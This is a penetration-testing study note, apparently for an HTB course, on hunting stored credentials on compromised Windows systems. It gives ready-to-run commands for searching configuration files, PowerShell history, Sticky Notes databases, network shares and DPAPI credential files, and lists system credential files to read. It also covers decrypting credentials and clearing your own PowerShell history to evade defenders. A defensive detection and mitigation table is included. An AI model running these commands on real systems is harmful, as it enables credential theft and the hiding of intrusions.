

---

`

# Credential Hunting

> **🎯 Objective:** Locate stored credentials (plaintext, encoded, or DPAPI-encrypted) on a compromised Windows system or network shares to gain local admin access, an Active Directory foothold, or domain privilege escalation.

---

## 📋 Overview

Credentials are the keys to the kingdom. Sysadmins and users frequently violate best practices by leaving passwords in configuration files, history logs, automated deployment scripts, or even desktop Sticky Notes. In Active Directory environments, loose permissions on network shares often expose sensitive files to all Domain Users.

**Key Hunting Vectors:**
1. Application Configuration Files (Cleartext in `.xml`, `.config`, etc.)
2. Browser Dictionary Files (Accidental password saves in Chrome)
3. Unattended Installation Files (`unattend.xml` auto-logon credentials)
4. PowerShell History & Encrypted Credentials (DPAPI-protected `.xml` files)
5. Network Shares & User Directories (Loose ACLs exposing `.kdbx`, `.rdp`, `.ppk`, Office docs)
6. Windows Sticky Notes Database (`plum.sqlite`)

---

## 🔍 Phase 1: Discovery & Enumeration

### Automated Enumeration
```powershell
# Standard Windows enumeration tools with credential hunting capabilities
.\winPEASany.exe quiet cmd
.\SharpUp.exe audit

# Network Share Credential Hunting (Run from a domain-joined machine)
.\Snaffler.exe -s -d domain.local -o snaffler_output.txt
```

### Manual Enumeration Commands

**1. Search File Contents for Strings (CMD)**
```cmd
# Search recursively, case-insensitive, print only filenames with matches
findstr /SIM /C:"password" *.xml *.ini *.txt *.config

# Search recursively, print line numbers (n), skip non-printable (p)
findstr /spin "password" *.*
```

**2. Search File Contents for Strings (PowerShell)**
```powershell
# Search specific directory for a pattern
Select-String -Path C:\Users\*\Documents\*.txt -Pattern "password" -CaseSensitive:$false
```

**3. Search for Sensitive File Extensions (CMD)**
```cmd
# Recursively search C:\ for specific extensions
where /R C:\ *.config *.rdp *.vnc *.cred
```

**4. Search for Sensitive File Extensions (PowerShell)**
```powershell
# Recursively search, ignoring access denied errors
Get-ChildItem -Path C:\ -Recurse -Include *.rdp, *.config, *.vnc, *.cred, *.kdbx, *.ppk -ErrorAction SilentlyContinue
```

**5. Locate Sticky Notes Database**
```powershell
# Check for the Sticky Notes SQLite database and its write-ahead log files
ls C:\Users\*\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite*
```

**6. Other Files of Interest (Manual Check)**
> [!INFO] Automated tools cover many of these, but manual verification is crucial.
- `%SYSTEMDRIVE%\pagefile.sys` (May contain cleartext memory dumps)
- `%WINDIR%\debug\NetSetup.log`
- `%WINDIR%\repair\sam`, `system`, `software`, `security`
- `%WINDIR%\System32\config\AppEvent.Evt`, `SecEvent.Evt`
- `%WINDIR%\System32\CCM\logs\*.log` (SCCM logs)
- `%USERPROFILE%\ntuser.dat`
- `C:\ProgramData\Configs\*`

---

## 💥 Phase 2: Exploitation

### Attack Vector 1: Network Share Harvesting
*If domain user folders have loose permissions (e.g., "Domain Users" have Read access to `\\FILE01\Users\*`).*
```powershell
# 1. Mount or browse the share
dir \\FILE01\Users\

# 2. Search for high-value extensions across all user folders
Get-ChildItem -Path \\FILE01\Users\ -Recurse -Include *.kdbx, *.vmdk, *.ppk, *.rdp, *password*.txt -ErrorAction SilentlyContinue

# 3. Download and crack/use found artifacts (e.g., KeePass .kdbx, SSH .ppk keys)
```

### Attack Vector 2: PowerShell History & Config Files
*If cleartext credentials are found in history or configs.*
```powershell
# Read ALL accessible users' history files (Run as Admin for full access)
foreach($user in ((ls C:\users).fullname)) {
    cat "$user\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt" -ErrorAction SilentlyContinue
}
```

### Attack Vector 3: Windows Sticky Notes Extraction
*Users often save passwords in Sticky Notes, unaware it's a queryable SQLite database.*

**Method A: Local PowerShell (Requires PSSQLite module)**
```powershell
# 1. Bypass execution policy for the session
Set-ExecutionPolicy Bypass -Scope Process -Force

# 2. Import the module (ensure PSSQLite is in your path)
Import-Module .\PSSQLite.psd1

# 3. Define the database path
$db = 'C:\Users\htb-student\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite'

# 4. Query the Note table for plaintext content
Invoke-SqliteQuery -Database $db -Query "SELECT Text FROM Note;" | Format-Table -Wrap
```

**Method B: Exfiltration to Attack Box (Recommended)**
```bash
# 1. Download ALL three related files (critical for SQLite integrity)
# plum.sqlite, plum.sqlite-shm, plum.sqlite-wal

# 2. Option 1: Open in "DB Browser for SQLite" and run:
# SELECT Text FROM Note;

# 3. Option 2: Use Linux 'strings' command for quick plaintext extraction
strings plum.sqlite-wal | grep -i "password\|admin\|root\|vcenter"
```

### Attack Vector 4: PowerShell Encrypted Credentials (DPAPI)
*If a `.xml` credential file is found. DPAPI ensures it can only be decrypted by the **same user** on the **same computer**.*
```powershell
# 1. Ensure you are executing this in the context of the user who created the file
# 2. Import and decrypt the credential object
$credential = Import-Clixml -Path 'C:\scripts\pass.xml'

# 3. Extract plaintext username and password
$credential.GetNetworkCredential().username
$credential.GetNetworkCredential().password
```

---

## 🧠 Phase 3: Post-Exploitation & Cleanup

Credential hunting is primarily a **read-only** activity, making it inherently stealthy. However, proper operational security must be maintained.

### Cleanup & Operational Security
```powershell
# 1. DO NOT delete the files you found (destroys evidence and alerts defenders).
# 2. If you downloaded modules (like PSSQLite) to the target, remove them:
Remove-Item -Path .\PSSQLite\ -Recurse -Force

# 3. Clear your own PowerShell history to avoid leaving traces of your enumeration:
Remove-Item (Get-PSReadLineOption).HistorySavePath -ErrorAction SilentlyContinue
```

---

## 🗺️ Exam Mental Model

```text
Credential Hunting
 ├── Config/History     ➔ findstr / Select-String for "password" in .xml, .txt, ConsoleHost_history.txt
 ├── Unattend.xml       ➔ Search C:\Windows\Panther\ ➔ Check for AutoLogon / Base64
 ├── Network Shares     ➔ Snaffler or Get-ChildItem for .kdbx, .ppk, .rdp, *password*.txt
 ├── Sticky Notes       ➔ Copy plum.sqlite + .shm + .wal ➔ Query "SELECT Text FROM Note;" or use `strings`
 ├── PS Clixml (DPAPI)  ➔ Import-Clixml ➔ .GetNetworkCredential().Password (Must be same user!)
 └── Other Files        ➔ pagefile.sys, NetSetup.log, CCM\logs, ntuser.dat
```

---

## 🛡️ Defensive Perspective

| Attack Vector | Detection (Windows Event Logs) | Mitigation |
|---|---|---|
| Network Share Exposure | Event ID 4663 (File access on share), 5140 (Share access) | Enforce strict NTFS/share permissions; disable "Domain Users" read access to personal folders. |
| Sticky Notes DB Access | Event ID 4663 (Access to `plum.sqlite` or `LocalState` folder) | User education; AppLocker/WDAC to restrict unauthorized SQLite viewers. |
| Config/History Files | Event ID 4663 (Access to sensitive directories like `C:\scripts\`) | Never store cleartext passwords in scripts; disable PSReadLine history logging via GPO. |
| DPAPI / Clixml Abuse | Event ID 4688 (Execution of scripts accessing `.xml` files) | Use Managed Service Accounts (gMSA) or Windows Credential Manager instead of exported Clixml files. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **Re-enumerate Post-Escalation**: Always re-check PowerShell history and config files for *all* users after gaining Local Admin. Previously "Access Denied" files are now readable.
> 2. **Sticky Notes are a Goldmine**: Always copy `plum.sqlite`, `.shm`, and `.wal` together. The `.wal` (Write-Ahead Log) often contains the most recent, uncommitted plaintext notes.
> 3. **`strings` is your friend**: When exfiltrating databases or log files to your attack box, `strings <file> | grep -i "pass"` is a fast, low-effort way to find plaintext secrets without setting up a SQLite viewer.
> 4. **Don't Blindly Trust Tools**: Automated scripts miss custom file names or unusual directories. Knowing manual `findstr`, `Select-String`, and `Get-ChildItem` syntax is mandatory for HTB and real-world engagements.

---

## 🔗 Related Topics
- [[Windows DPAPI Internals]]
- [[Active Directory Credential Dumping (NTDS.dit, LSASS)]]
- [[Network Share Enumeration & Snaffler]]
- [[PowerShell Security & Constrained Language Mode]]

---

## 🧪 Practice
- [ ] Spawn a Windows HTB machine and manually locate the `ConsoleHost_history.txt` file for multiple users.
- [ ] Create a dummy Sticky Note with a fake password, locate the `plum.sqlite` files, and extract the text using the `strings` command on your attack box.
- [ ] Practice the `Get-ChildItem` recursive search for `.rdp` and `.config` files, ensuring you use `-ErrorAction SilentlyContinue` to avoid permission spam.
- [ ] Create a dummy credential file (`Get-Credential | Export-Clixml -Path C:\temp\test.xml`), then practice decrypting it using `.GetNetworkCredential()`.
```

### Key Additions Based on New Lecture:
1. **Network Shares & Snaffler**: Added explicit commands for hunting loose permissions on network drives, targeting high-value extensions (`.kdbx`, `.ppk`, `.rdp`).
2. **Refined Search Commands**: Cleaned up the lecture's `findstr` and `Get-ChildItem` examples into reliable, copy-pasteable formats with clear flag explanations.
3. **Sticky Notes Deep Dive**: Added a dedicated exploitation vector for `plum.sqlite`, including the critical detail that you must download the `.sqlite`, `.shm`, and `.wal` files together, plus both PowerShell and Linux `strings` extraction methods.
4. **Other Files of Interest**: Consolidated the lecture's list of obscure but valuable files (`pagefile.sys`, `NetSetup.log`, `CCM\logs`, etc.) into a clean, scannable reference block.
5. **Mental Model & Takeaways**: Updated to reflect the new vectors, emphasizing the `strings` utility and the danger of blind reliance on automated enumeration tools.